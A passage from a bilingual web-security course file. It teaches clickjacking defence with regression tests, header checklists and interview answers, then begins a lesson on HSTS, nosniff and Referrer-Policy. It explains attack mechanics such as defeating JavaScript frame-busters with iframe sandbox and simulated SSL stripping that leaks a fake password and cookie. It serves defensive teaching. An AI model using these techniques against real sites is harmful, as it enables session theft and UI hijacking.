  assert.equal(res.body.error, 'FRAMING_NOT_ALLOWED');

  const verdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: res.headers,
  });
  assert.equal(verdict.allowed, false);
});

test('3. Approved partner portal can frame read-only /embed/room-schedule, unapproved origin cannot', () =&gt; {
  const res = app.handleRequest({ method: 'GET', path: '/embed/room-schedule' });
  assert.equal(res.status, 200);

  const okPartner = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://portal.fpt.edu.vn'],
    httpHeaders: res.headers,
  });
  assert.equal(okPartner.allowed, true);

  const fakePartner = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://fake-fpt.example'],
    httpHeaders: res.headers,
  });
  assert.equal(fakePartner.allowed, false);
});

test('4. Nested double-framing chain is rejected when top ancestor is untrusted', () =&gt; {
  const res = app.handleRequest({ method: 'GET', path: '/embed/room-schedule' });
  const nested = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example', 'https://portal.fpt.edu.vn'],
    httpHeaders: res.headers,
  });
  assert.equal(nested.allowed, false);
  assert.match(nested.enforcedBy, /rejected ancestor https:&#92;/&#92;/free-voucher&#92;.example/);
});

test('5. default-src self alone does NOT protect against framing', () =&gt; {
  const verdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: { 'Content-Security-Policy': "default-src 'self'" },
  });
  assert.equal(verdict.allowed, true);
});

test('6. Obsolete ALLOW-FROM and &lt;meta&gt; tags do NOT block framing on modern browsers', () =&gt; {
  const allowFromVerdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: { 'X-Frame-Options': 'ALLOW-FROM https://portal.fpt.edu.vn' },
  });
  assert.equal(allowFromVerdict.allowed, true);

  const metaOnlyVerdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: {},
    metaTags: { cspFrameAncestors: "frame-ancestors 'none'", xFrameOptions: 'DENY' },
  });
  assert.equal(metaOnlyVerdict.allowed, true);
  assert.equal(metaOnlyVerdict.metaIgnored, true);
});

test('7. Legacy browser without CSP frame-ancestors still blocks via X-Frame-Options DENY', () =&gt; {
  const res = app.handleRequest({ method: 'GET', path: '/account/settings' });
  const legacyVerdict = evaluateFramingDecision({
    targetOrigin: app.origin,
    ancestorChain: ['https://free-voucher.example'],
    httpHeaders: res.headers,
    supportsCspFrameAncestors: false,
  });
  assert.equal(legacyVerdict.allowed, false);
  assert.equal(legacyVerdict.enforcedBy, 'X-Frame-Options: DENY');
});</code></pre>
<p>Output thật khi chạy <code>node --test chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code>:</p>
<div class="out">✔ 1. Sensitive page sends both CSP frame-ancestors none and X-Frame-Options DENY (1.232375ms)
✔ 2. Cross-site iframe request to /account/settings is blocked by server Fetch Metadata and browser CSP (0.301542ms)
✔ 3. Approved partner portal can frame read-only /embed/room-schedule, unapproved origin cannot (0.165709ms)
✔ 4. Nested double-framing chain is rejected when top ancestor is untrusted (0.097292ms)
✔ 5. default-src self alone does NOT protect against framing (0.080333ms)
✔ 6. Obsolete ALLOW-FROM and &lt;meta&gt; tags do NOT block framing on modern browsers (0.07175ms)
✔ 7. Legacy browser without CSP frame-ancestors still blocks via X-Frame-Options DENY (0.062125ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 63.705</div>

<h3>8. Ở công ty làm thế nào</h3>
<p>Trong các đội ngũ sản phẩm thật (kể cả khi bạn đi thực tập OJT hay làm cổng doanh nghiệp), chống Clickjacking luôn đi theo một checklist review PR và kiến trúc rõ ràng:</p>
<ul>
  <li><strong>Cấm nhúng mặc định ở mọi nơi:</strong> Mọi trang HTML, trang đăng nhập, màn hình cấp quyền OAuth và trang báo lỗi đều kế thừa <code>Content-Security-Policy: frame-ancestors 'none'</code> + <code>X-Frame-Options: DENY</code> từ đúng một tầng middleware hoặc gateway trung tâm.</li>
  <li><strong>Cô lập widget nhúng ra tuyến riêng:</strong> Khi bộ phận sản phẩm hỏi "Cho đối tác X nhúng lịch của mình nhé?", kỹ sư <em>không bao giờ</em> nới lỏng header toàn trang. Họ tạo riêng tuyến chỉ-đọc (kiểu <code>/embed/*</code>) với danh sách origin đối tác cụ thể (tuyệt đối không dùng <code>frame-ancestors *</code> hay <code>frame-ancestors https:</code> cho trang có đăng nhập!).</li>
  <li><strong>Không để hai tầng cấu hình đánh nhau:</strong> Chỉ định rõ đúng một tầng sở hữu header chống nhúng khung cho mỗi route, và chạy bài kiểm khói (smoke test) đi <em>xuyên qua</em> Nginx/Cloudflare ở môi trường staging để bắt sớm lỗi rớt <code>add_header</code> trước khi lên production.</li>
  <li><strong>Triển khai từng bước trên hệ thống cũ:</strong> Trước khi siết <code>frame-ancestors</code> trên ứng dụng nội bộ lâu năm, bật <code>Content-Security-Policy-Report-Only: frame-ancestors 'self'; report-to csp-endpoint</code> khoảng 1–2 tuần để phát hiện các cổng đối tác đang nhúng hợp pháp mà không làm gián đoạn nghiệp vụ.</li>
</ul>

<p><strong>Bảng đối chiếu: Cách làm CHƯA ĐỦ mà nhiều người tưởng đủ vs. Cách làm đúng:</strong></p>
<table>
  <thead>
    <tr>
      <th>Cách làm trông có vẻ an toàn (CHƯA ĐỦ!)</th>
      <th>Vì sao vẫn thủng trong thực tế</th>
      <th>Cách làm đúng</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Chỉ dựa vào token CSRF</td>
      <td>Nạn nhân bấm đúng nút trên trang thật nằm trong iframe, nên chính trang bạn tự gửi token CSRF hợp lệ</td>
      <td>Luôn gửi <code>CSP: frame-ancestors 'none'</code> + <code>X-Frame-Options: DENY</code> song song với chống CSRF</td>
    </tr>
    <tr>
      <td>Viết đoạn JS frame-buster (<code>if (top !== self)</code>)</td>
      <td>Bị vô hiệu hoá ngay lập tức bằng <code>&lt;iframe sandbox="allow-forms"&gt;</code> hoặc <code>sandbox="allow-scripts allow-forms"</code></td>
      <td>Khoá nhúng khung bằng HTTP response header, không dùng JS phía client làm lớp chính</td>
    </tr>
    <tr>
      <td>Đặt <code>Content-Security-Policy: default-src 'self'</code> (thiếu <code>frame-ancestors</code>)</td>
      <td><code>frame-ancestors</code> KHÔNG BAO GIỜ kế thừa từ <code>default-src</code>; trang vẫn bị nhúng tự do</td>
      <td>Khai báo tường minh <code>frame-ancestors 'none'</code> (hoặc <code>'self'</code> / danh sách nguồn gốc cụ thể)</td>
    </tr>
    <tr>
      <td>Dùng <code>X-Frame-Options: ALLOW-FROM https://partner.example</code></td>
      <td>Đã lỗi thời và bị bỏ qua hoàn toàn trên Chrome, Firefox, Safari, Edge hiện đại</td>
      <td>Dùng <code>Content-Security-Policy: frame-ancestors 'self' https://partner.example</code></td>
    </tr>
    <tr>
      <td>Đặt <code>frame-ancestors</code> hoặc <code>X-Frame-Options</code> trong thẻ <code>&lt;meta&gt;</code></td>
      <td>Bị trình duyệt bỏ qua theo đúng đặc tả W3C CSP và HTML</td>
      <td>Gửi dưới dạng HTTP response header thật từ Express, Next.js, Nginx hoặc Spring</td>
    </tr>
    <tr>
      <td>Tắt toàn cục <code>frameOptions().disable()</code> trong Spring Boot để mở H2 console</td>
      <td>Mở toang lỗ hổng Clickjacking cho trang đăng nhập, quản trị và tài khoản trên production</td>
      <td>Giữ <code>deny()</code> toàn cục; khoanh H2 console trong <code>@Profile("dev")</code> kèm <code>sameOrigin()</code></td>
    </tr>
  </tbody>
</table>

<p><strong>Tự kiểm header chống Clickjacking trên server cục bộ trong 5 giây bằng <code>curl -I</code></strong> (lệnh minh hoạ — thay đúng cổng Express, Next.js hoặc Spring Boot của bạn):</p>
<pre><code class="language-bash"><span class="tok-comment"># Kiểm tra header chống nhúng khung ở cả trang bình thường lẫn trang lỗi 404</span>
curl -sI http://127.0.0.1:3000/account/settings | grep -iE '^(http/|content-security-policy:|x-frame-options:)'
curl -sI http://127.0.0.1:3000/does-not-exist   | grep -iE '^(http/|content-security-policy:|x-frame-options:)'</code></pre>

<h3>9. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Bên mình đã gắn Synchronizer CSRF token cho mọi tuyến POST rồi — ứng dụng có còn bị Clickjacking không?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Có! Token CSRF chỉ chặn request giả mạo từ trang ngoài không đọc được token của mình. Còn trong Clickjacking, kẻ xấu nhúng <em>chính trang thật</em> của mình vào iframe tàng hình để cú bấm chuột của nạn nhân rơi vào nút thật — và chính trang của mình tự gửi token CSRF hợp lệ đi. Muốn chặn Clickjacking phải dùng HTTP response header (<code>CSP: frame-ancestors 'none'</code> kèm <code>X-Frame-Options: DENY</code>), hỗ trợ thêm bằng cookie <code>SameSite=Lax</code> và <code>Sec-Fetch-Dest</code>.</li>
  <li><strong>"Sao phải gửi <code>CSP: frame-ancestors</code> khi đã có <code>X-Frame-Options</code> — và gửi cả hai cùng lúc thì cái nào thắng?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> <code>frame-ancestors</code> là chuẩn hiện đại: nó cho phép khai báo nhiều nguồn gốc đối tác tin cậy (trong khi <code>ALLOW-FROM</code> của <code>X-Frame-Options</code> đã lỗi thời và bị bỏ qua), kiểm tra <em>toàn bộ</em> chuỗi khung cha lồng nhau, và hỗ trợ triển khai dần bằng <code>Report-Only</code>. Khi gửi đồng thời cả hai, trình duyệt hiện đại tuân theo <code>frame-ancestors</code> và bỏ qua <code>X-Frame-Options</code>, còn trình duyệt đời cũ thì dùng <code>X-Frame-Options</code> làm lớp dự phòng. Nhớ thêm: <code>frame-ancestors</code> không kế thừa từ <code>default-src</code> và không có tác dụng nếu đặt trong thẻ <code>&lt;meta&gt;</code>.</li>
  <li><strong>"Vì sao đoạn JavaScript frame-buster kiểu <code>if (top !== self) top.location = self.location</code> bị coi là không an toàn?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Vì kẻ xấu kiểm soát thẻ <code>&lt;iframe&gt;</code> bên ngoài nên chỉ cần gắn <code>sandbox="allow-forms"</code> (tắt JavaScript nhưng vẫn cho form HTML gửi đi) hoặc <code>sandbox="allow-scripts allow-forms"</code> mà bỏ <code>allow-top-navigation</code> (cho chạy script nhưng chặn đổi <code>top.location</code>). Luật cấm nhúng khung bắt buộc phải để trình duyệt thực thi từ HTTP response header trước khi vẽ trang.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <p><strong>Nhiệm vụ — Vá tuyến <code>/embed/internal-preview</code> cấu hình sai trong LabFlow và khoá bằng Test số 8:</strong> Mở tệp <code>chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</code> và tìm khối <code>// TODO (Practice)</code> bên trong <code>createFramingHardenedLabFlowApp</code> → <code>handleRequest</code> ở nhánh <code>GET /embed/internal-preview</code>. Hiện tại tuyến này đang trả <code>frame-ancestors *</code>, thiếu <code>X-Frame-Options</code> và không kiểm Fetch Metadata — khiến mọi trang độc đều nhúng được bản đồ phòng lab nội bộ!</p>
  <ol>
    <li>Chạy <code>node chay/sec-5-3-clickjacking/01-clickjacking-va-nhung-khung.mjs</code> và <code>node chay/sec-5-3-clickjacking/02-xfo-vs-frame-ancestors.mjs</code> trên máy bạn, đọc kỹ từng dòng kết quả. (Thưởng thêm tự chọn: chạy <code>05-lab-trinh-duyet-cuc-bo.mjs</code> rồi kéo thanh trượt độ mờ trên Chrome để thấy tận mắt bẫy iframe!)</li>
    <li>Mở <code>chay/sec-5-3-clickjacking/03-phong-thu-da-lop-clickjacking.mjs</code>, sửa nhánh <code>/embed/internal-preview</code> để gửi <code>Content-Security-Policy: default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'</code> cùng <code>X-Frame-Options: SAMEORIGIN</code>, và trả HTTP <code>403</code> kèm <code>{ error: 'INTERNAL_PREVIEW_SAME_ORIGIN_ONLY' }</code> mỗi khi <code>isFramedRequest &amp;&amp; fetchSite &amp;&amp; fetchSite !== 'same-origin' &amp;&amp; fetchSite !== 'none'</code>:
<pre><code class="language-javascript">if (method === 'GET' &amp;&amp; path === '/embed/internal-preview') {
  const internalHeaders = {
    'Content-Type': 'text/html; charset=utf-8',
    'Content-Security-Policy': "default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'self'",
    'X-Frame-Options': 'SAMEORIGIN',
    'X-Content-Type-Options': 'nosniff',
  };
  if (isFramedRequest &amp;&amp; fetchSite &amp;&amp; fetchSite !== 'same-origin' &amp;&amp; fetchSite !== 'none') {
    return { status: 403, headers: internalHeaders, body: { error: 'INTERNAL_PREVIEW_SAME_ORIGIN_ONLY' } };
  }
  return { status: 200, headers: internalHeaders, body: { preview: 'lab-floorplan', internalOnly: true } };
}</code></pre>
    </li>
    <li>Mở <code>chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code> và thêm Test số 8 khẳng định rằng <code>/embed/internal-preview</code> cho phép nhúng từ <code>['https://app.labflow.vn']</code>, chặn nhúng từ <code>['https://free-voucher.example']</code> (cả khi đánh giá qua <code>evaluateFramingDecision</code> lẫn giả lập trình duyệt cũ <code>supportsCspFrameAncestors: false</code>), và trả HTTP <code>403</code> mã lỗi <code>INTERNAL_PREVIEW_SAME_ORIGIN_ONLY</code> khi nhận <code>Sec-Fetch-Dest: iframe</code> kèm <code>Sec-Fetch-Site: cross-site</code>.</li>
    <li>Chạy <code>node --test chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code> để xác nhận cả 8 test đều xanh.</li>
  </ol>
  <p><strong>Đạt khi:</strong> lệnh <code>node --test chay/sec-5-3-clickjacking/04-test-hoi-quy-clickjacking.mjs</code> in ra <code>tests 8</code>, <code>pass 8</code>, <code>fail 0</code>, và bạn tự giải thích được trong 1 câu vì sao <code>frame-ancestors 'self'</code> + <code>X-Frame-Options: SAMEORIGIN</code> chặn được chuỗi lồng nhau <code>evil.example -&gt; app.labflow.vn -&gt; /embed/internal-preview</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Clickjacking / UI Redressing (cướp cú bấm / ngụy trang giao diện)</span><span class="v">Kiểu tấn công chồng một trang web thật vào khung tàng hình phía trên nút giả để nạn nhân vô tình bấm vào nút nhạy cảm.</span></div>
  <div class="kv"><span class="k"><code>CSP: frame-ancestors</code> (chỉ thị khung cha trong CSP)</span><span class="v">Chỉ thị HTTP hiện đại của Content Security Policy quy định những nguồn gốc nào được nhúng trang trên toàn bộ chuỗi khung cha.</span></div>
  <div class="kv"><span class="k"><code>X-Frame-Options</code> (header chống nhúng khung đời cũ)</span><span class="v">HTTP response header cũ hỗ trợ <code>DENY</code> và <code>SAMEORIGIN</code> (<code>ALLOW-FROM</code> đã lỗi thời và bị trình duyệt mới bỏ qua).</span></div>
  <div class="kv"><span class="k">Ancestor chain (chuỗi khung cha)</span><span class="v">Toàn bộ các khung bọc bên ngoài từ tab trình duyệt cấp cao nhất tới khung cha trực tiếp; <code>frame-ancestors</code> kiểm tất cả chúng.</span></div>
  <div class="kv"><span class="k">Frame-busting script (đoạn mã JS tự phá khung)</span><span class="v">Đoạn JavaScript cũ (<code>if (top !== self)</code>) tìm cách thoát khỏi iframe — dễ dàng bị vô hiệu hoá bằng thuộc tính <code>&lt;iframe sandbox&gt;</code>.</span></div>
  <div class="kv"><span class="k"><code>&lt;iframe sandbox&gt;</code> (hộp cát khung nhúng)</span><span class="v">Thuộc tính HTML giới hạn quyền của trang bên trong iframe — bị kẻ xấu lợi dụng để tắt JS frame-buster trong khi vẫn bật <code>allow-forms</code>.</span></div>
  <div class="kv"><span class="k"><code>Sec-Fetch-Dest</code> (đích tải trong Fetch Metadata)</span><span class="v">Header do trình duyệt tự gửi cho biết đích tải request (như <code>document</code> hay <code>iframe</code>) giúp server chặn sớm yêu cầu nhúng trái phép.</span></div>
  <div class="kv"><span class="k">Double-Clickjacking (cướp cú bấm đúp)</span><span class="v">Biến thể lợi dụng độ trễ và cửa sổ bật lên thay cho iframe, tráo cửa sổ giữa hai cú bấm nhanh để vượt qua <code>frame-ancestors</code>.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Clickjacking (CWE-1021) cướp cú bấm chuột thật của nạn nhân bằng cách chồng một thẻ <code>&lt;iframe&gt;</code> tàng hình chứa giao diện thật của bạn lên trên nút mồi — đó là lý do <strong>token CSRF không chặn được nó</strong>.</li>
  <li>Đừng tin đoạn JS tự phá khung (<code>if (top !== self)</code>): chỉ một thuộc tính <code>&lt;iframe sandbox="allow-forms"&gt;</code> là vô hiệu hoá sạch.</li>
  <li>Đặt <code>Content-Security-Policy: frame-ancestors 'none'</code> đi cặp <code>X-Frame-Options: DENY</code> làm mặc định toàn cục trên Express, Next.js, Nginx và Spring Boot (luôn nhớ: <code>frame-ancestors</code> không kế thừa <code>default-src</code>, không chạy trong thẻ <code>&lt;meta&gt;</code>, và ghi đè <code>X-Frame-Options</code> trên trình duyệt mới).</li>
  <li>Tuyệt đối bỏ <code>X-Frame-Options: ALLOW-FROM</code>; khi cần nhúng widget cho đối tác hợp pháp, tách riêng sang route chỉ-đọc với danh sách <code>frame-ancestors</code> tường minh để chặn cả chuỗi khung lồng nhau.</li>
  <li>Phòng thủ đa lớp: ghép <code>frame-ancestors</code> + <code>X-Frame-Options</code> + cookie <code>SameSite=Lax</code>/<code>Strict</code> + kiểm <code>Sec-Fetch-Dest: iframe</code> ở server + xác nhận mạnh (mật khẩu/MFA) cho thao tác huỷ diệt.</li>
  <li>Khoá chống tụt lùi cấu hình (rớt <code>add_header</code> trong Nginx hay lỡ bật <code>frameOptions().disable()</code> trong Spring) bằng test tự động <code>node:test</code> và kiểm <code>curl -I</code> trong CI.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Clickjacking Defense Cheat Sheet</span><span class="lc-sub">Tài liệu chuẩn mực nhất của OWASP về CSP frame-ancestors, X-Frame-Options, cookie SameSite và vì sao JS frame-buster đã lỗi thời.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/clickjacking" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Clickjacking</span><span class="lc-sub">Bộ lab tương tác miễn phí luyện Clickjacking cơ bản, form điền sẵn qua URL, vượt frame-buster bằng sandbox, bấm nhiều bước và ghép DOM XSS.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/1021.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-1021: Improper Restriction of Rendered UI Layers or Frames</span><span class="lc-sub">Đặc tả chính thức về điểm yếu CWE-1021 hay xuất hiện trong báo cáo pentest, rà soát bảo mật và cảnh báo máy quét tự động.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/frame-ancestors" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — CSP: frame-ancestors</span><span class="lc-sub">Tài liệu chuẩn trình duyệt về cú pháp frame-ancestors, quy tắc kiểm chuỗi khung cha và lý do không kế thừa default-src hay thẻ meta.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Frame-Options" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — X-Frame-Options</span><span class="lc-sub">Hành vi chính xác của DENY, SAMEORIGIN và cảnh báo ALLOW-FROM đã ngừng hỗ trợ trên trình duyệt hiện đại.</span></span>
</a>
<a class="link-card" href="https://docs.spring.io/spring-security/reference/servlet/exploits/headers.html" target="_blank" rel="noopener">
  <span class="lc-ico">🍃</span>
  <span class="lc-body"><span class="lc-title">Spring Security Reference — Security HTTP Response Headers</span><span class="lc-sub">Hướng dẫn chính thức Spring Security 6 về mặc định X-Frame-Options: DENY, tuỳ biến frameOptions và cấu hình CSP header.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-5-4-header" target="_blank" rel="noopener">
  <span class="lc-ico">➡️</span>
  <span class="lc-body"><span class="lc-title">Bài tiếp theo: 5.4 — Checklist header bảo mật</span><span class="lc-sub">Hoàn thiện trọn bộ header bảo mật trình duyệt với HSTS, X-Content-Type-Options: nosniff, Referrer-Policy và lệnh kiểm curl.</span></span>
</a>
<a class="link-card" href="/courses/nginx" target="_blank" rel="noopener">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Đọc thêm: Khoá Nginx</span><span class="lc-sub">Làm chủ reverse proxy, quy tắc kế thừa add_header trong từng khối location và cấu hình TLS thực chiến trên VPS.</span></span>
</a>
</div>
`,
    },
    {
      title: "5.4 — Security headers checklist|||5.4 — Checklist header bảo mật",
      slug: "sec-5-4-header",
      type: "LESSON",
      isFreePreview: true,
      description: "Nắm trọn bộ HTTP security headers chuẩn production — HSTS chống SSL stripping, X-Content-Type-Options: nosniff chặn MIME sniffing, Referrer-Policy chống rò token, Permissions-Policy, COOP/CORP, Cache-Control — cấu hình trên Express/Helmet, Next.js, Nginx, Spring Boot và kiểm chứng bằng curl kèm 7 test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 5 · Lesson 5.4 · CSRF, CORS &amp; Clickjacking</span>
<h2>One HTTP response envelope, six built-in browser shields — your production Security Headers checklist</h2>
<p class="lead">Across Chapter 5, you saw how a single missing response header leaves your users wide open: CSRF defenses (<a href="/courses/web-security/learn?lessonSlug=sec-5-1-csrf">Lesson 5.1</a>), strict CORS rules (<a href="/courses/web-security/learn?lessonSlug=sec-5-2-cors">Lesson 5.2</a>), and anti-framing headers (<a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Lesson 5.3</a>) — right alongside CSP from <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>. Now it is time to complete the entire browser armor set. Every modern browser ships with powerful security switches that stay <strong>off or relaxed</strong> until your server flips them on via HTTP response headers — mapped directly to <strong>OWASP Top 10:2025</strong> categories <strong>A02:2025 Security Misconfiguration</strong> (formerly <strong>A05:2021</strong>) and <strong>A04:2025 Cryptographic Failures</strong> (formerly <strong>A02:2021</strong>), as well as <strong>CWE-693</strong> (Protection Mechanism Failure) and <strong>CWE-319</strong> (Cleartext Transmission of Sensitive Information). In this lesson, you will see three real attacks when headers are missing, master <code>Strict-Transport-Security</code> (HSTS), <code>X-Content-Type-Options: nosniff</code>, <code>Referrer-Policy</code>, and the full production checklist, configure them cleanly across Express/Helmet, Next.js, Nginx, and Spring Boot, verify every route with <code>curl</code>, and lock them in with 7 automated regression tests.</p>

<div class="callout warn"><strong>Ethics first:</strong> every attack simulation, header audit, and local HTTP server in this lesson runs strictly inside your own machine (in-memory Node.js scripts or <code>127.0.0.1</code>). Never run automated header scanners or downgrade tests against websites or school portals you do not own or have written permission to test.</div>

<h3>1. Why HTTP response headers are the cheapest armor on the web — and 3 attacks when they are missing</h3>
<p>Think of an HTTP response like a sealed courier package leaving your server for the user&#39;s browser. The <strong>body</strong> is what is inside the box (HTML, JSON, or an image). The <strong>HTTP response headers</strong> are the bright handling instructions stamped on the outside of the box: <em>"Only deliver this in an armored truck (HTTPS)"</em>, <em>"Trust the label on the jar — never open it and guess what is inside"</em>, and <em>"Do not write the full return address on outgoing mail."</em> You do not have to write a single line of complex cryptography to activate these protections — Chrome, Firefox, Edge, and Safari already built them for you. You only have to stamp the right headers on the envelope.</p>
<p>Consider three everyday scenarios that hit student capstone projects (SWP391), OJT internships, and real VPS deployments alike:</p>
<ul>
  <li><strong>Public Wi-Fi at a campus cafe (Missing HSTS):</strong> Modern browsers (Chrome 90+ since 2021, Firefox, and Safari) now try <code>https://</code> first when you type a bare domain like <code>labflow.vn</code>. However, cleartext HTTP still happens whenever a student clicks an old <code>http://</code> link or bookmark, types <code>http://</code> explicitly, uses an older browser or mobile WebView without HTTPS-First mode, or when a Wi-Fi attacker blocks the initial HTTPS attempt so the browser silently falls back to <code>http://</code>. Even if your Nginx redirects <code>http://</code> to <code>https://</code> with a <code>301</code>, an attacker on the same cafe Wi-Fi can intercept that very first unencrypted packet, keep the victim on HTTP while talking HTTPS to your real server, and silently read every login password and session cookie. That is why <strong>HSTS is still essential</strong>: it forces <code>https://</code> locally before any packet leaves the device, blocks silent fallback to HTTP, and removes the certificate-error bypass button.</li>
  <li><strong>User-uploaded attachments (Missing <code>nosniff</code>):</strong> In a lab-booking app or internal issue tracker, a user uploads a harmless-looking <code>.txt</code> note whose content happens to contain HTML and <code>&lt;script&gt;</code> tags. If a misconfigured endpoint or storage server omits <code>Content-Type</code> (or returns an ambiguous type like <code>application/octet-stream</code> / <code>unknown/unknown</code>) without sending <code>X-Content-Type-Options: nosniff</code> — or on older browsers like legacy IE even with <code>text/plain</code> — the browser can "sniff" the first bytes, decide "this looks like HTML!", and execute the attacker&#39;s JavaScript inside your origin. On modern browsers, missing <code>nosniff</code> also lets tags like <code>&lt;script src="/api/data.json"&gt;</code> execute non-JavaScript responses.</li>
  <li><strong>Password-reset or OAuth URLs (Missing or unsafe <code>Referrer-Policy</code>):</strong> A user clicks a reset link like <code>https://app.labflow.vn/reset-password?token=rst_live_99a8f2c1</code>. While on that page, they click a link to an external documentation site — or the page loads a third-party badge/analytics image. If the browser sends the full URL in the outgoing <code>Referer</code> header, that third-party server&#39;s access log now holds your user&#39;s secret password-reset token!</li>
</ul>
<p><strong>What if a developer says: "I already installed a Let&#39;s Encrypt SSL certificate and added a 301 HTTP-to-HTTPS redirect in Nginx — why do I still need HSTS?"</strong> Because a <code>301</code> redirect only happens <em>after</em> the browser sends an unencrypted HTTP request across the network! Whoever controls the Wi-Fi router sees that first HTTP request before your Nginx ever gets a chance to reply with <code>301</code>. With <strong>HSTS</strong> enabled, the browser remembers your rule locally and rewrites <code>http://</code> to <code>https://</code> <em>inside the user&#39;s own device</em> before a single TCP packet hits the Wi-Fi network.</p>

<h3>2. See it with your own eyes: SSL Stripping, MIME Sniffing, and Referer Token Leaks</h3>
<p>Run <strong>Demo 1</strong> (<code>chay/sec-5-4-header/01-tan-cong-thieu-header.mjs</code>) using pure built-in Node.js (zero npm installs, runs completely locally in memory). This local simulation walks through three real failure modes — clicking an <code>http://</code> link without HSTS, MIME sniffing when <code>Content-Type</code> is missing/ambiguous (or on legacy browsers) without <code>nosniff</code>, and token leakage under <code>Referrer-Policy: unsafe-url</code> — and shows how the right headers stop each one:</p>
<pre><code class="language-bash">node chay/sec-5-4-header/01-tan-cong-thieu-header.mjs</code></pre>
<p>Here is the core logic inside <code>01-tan-cong-thieu-header.mjs</code> showing exactly how a browser evaluates HSTS cache upgrades, MIME sniffing decisions, and outgoing <code>Referer</code> headers:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-5-4-header/01-tan-cong-thieu-header.mjs (excerpt)</span>
function simulateTransportVisit({ url, browserHstsCache, attackerOnWifi }) {
  const parsed = new URL(url);
  const hstsEntry = browserHstsCache.get(parsed.hostname);
  const nowSec = 1_790_000_000;

  let actualProtocol = parsed.protocol;
  let upgradedByHsts = false;

  if (parsed.protocol === 'http:' &amp;&amp; hstsEntry &amp;&amp; hstsEntry.expiresAt &gt; nowSec) {
    actualProtocol = 'https:';
    upgradedByHsts = true;
  }

  if (actualProtocol === 'http:' &amp;&amp; attackerOnWifi) {
    return {
      upgradedByHsts,
      wireProtocol: 'http:',
      mitmIntercepted: true,
      leakedSecret: 'password=SinhVienFPT@2026 &amp; Cookie: sid=lab_sess_84a1',
    };
  }
  return { upgradedByHsts, wireProtocol: 'https:', mitmIntercepted: false, leakedSecret: null };
}

function simulateBrowserMimeDecision({ contentType, xContentTypeOptions, body, isLegacyBrowser = false }) {
  const nosniff = (xContentTypeOptions || '').toLowerCase().trim() === 'nosniff';
  const normalizedType = (contentType || '').toLowerCase().trim();
  const missingOrAmbiguous =
    normalizedType === '' ||
    normalizedType === 'application/octet-stream' ||
    normalizedType === 'unknown/unknown';
  const looksLikeHtmlScript = /&lt;script[&#92;s&gt;]/i.test(body);

  <span class="tok-comment">// Modern browsers sniff HTML when Content-Type is missing/ambiguous;</span>
  <span class="tok-comment">// legacy browsers (e.g. old IE) also sniffed declared text/plain.</span>
  const canSniff = missingOrAmbiguous || (isLegacyBrowser &amp;&amp; normalizedType.startsWith('text/plain'));
  if (!nosniff &amp;&amp; canSniff &amp;&amp; looksLikeHtmlScript) {
    return { effectiveType: 'text/html (sniffed!)', scriptExecuted: true };
  }
  return { effectiveType: contentType || 'application/octet-stream (no sniffing)', scriptExecuted: false };
}</code></pre>
<div class="out">=== DEMO 1: 3 RỦI RO THẬT KHI THIẾU SECURITY HEADERS (LABFLOW) ===

[1A] Bấm link/gõ http://app.labflow.vn/login trên Wi-Fi công cộng (CHƯA có HSTS):
     -&gt; Giao thức gửi ra mạng : http:
     -&gt; Kẻ xấu chặn SSL Strip : true
     -&gt; Dữ liệu bị đọc trộm   : password=SinhVienFPT@2026 &amp; Cookie: sid=lab_sess_84a1
[1B] Bấm lại link http://app.labflow.vn/login (SAU KHI trình duyệt đã lưu HSTS):
